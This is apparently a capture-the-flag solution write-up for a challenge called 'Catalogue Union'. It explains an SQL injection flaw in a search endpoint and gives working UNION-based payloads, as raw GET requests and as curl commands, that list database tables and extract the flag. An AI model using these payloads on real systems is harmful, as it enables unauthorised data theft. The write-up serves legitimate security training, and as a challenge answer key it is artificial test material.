# Catalogue Union / CATALOUGE UNION FILES — Solution

## Vulnerability
SQL injection in the search endpoint. The search query is interpolated directly into SQL.

## Exploit
Use UNION-based SQL injection to extract the flag from another table.

### Step 1: Determine column count
```
GET /search?q=' UNION SELECT 1,2--
```

### Step 2: Find tables
```
GET /search?q=' UNION SELECT name,sql FROM sqlite_master--
GET /search?q=' UNION SELECT table_name,column_name FROM information_schema.columns--
```

### Step 3: Extract flag
```
GET /search?q=' UNION SELECT flag,1 FROM flag--
GET /search?q=' UNION SELECT dispatch,1 FROM dispatch--
GET /search?q=' UNION SELECT receipt,1 FROM sealed--
```

### curl
```bash
# Enumerate tables (SQLite)
curl "http://HOST:PORT/search?q=%27%20UNION%20SELECT%20name,sql%20FROM%20sqlite_master--"

# Extract flag (adjust table/column names)
curl "http://HOST:PORT/search?q=%27%20UNION%20SELECT%20flag,1%20FROM%20flag--"
```
